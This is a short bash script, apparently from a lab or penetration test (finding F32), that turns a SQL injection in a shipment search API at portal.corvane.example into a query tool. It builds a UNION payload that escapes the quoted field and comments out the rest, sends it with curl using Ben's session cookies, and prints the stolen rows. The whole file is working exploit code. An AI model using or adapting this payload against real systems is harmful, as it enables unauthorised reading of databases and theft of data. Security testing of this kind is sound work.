#!/bin/bash
# union.sh "SELECT ...": runs a query through the shipment search's
# SQL injection (F32), signed in as Ben, and prints the first three
# columns of every row it returns. The query must have 7 columns, the
# last a date and time, to fit the search's own query. Line breaks
# become spaces: in the payload, one would end the -- comment early.
# LAB ONLY.
sql=$(echo "$1" | tr -s '\n ' '  ')
q="\\') UNION $sql -- "
curl -s -b ben.jar -G https://portal.corvane.example/api/shipments \
  --data-urlencode "q=$q" |
  jq -r '.shipments[] | [.ref, .origin, .destination] | @tsv'
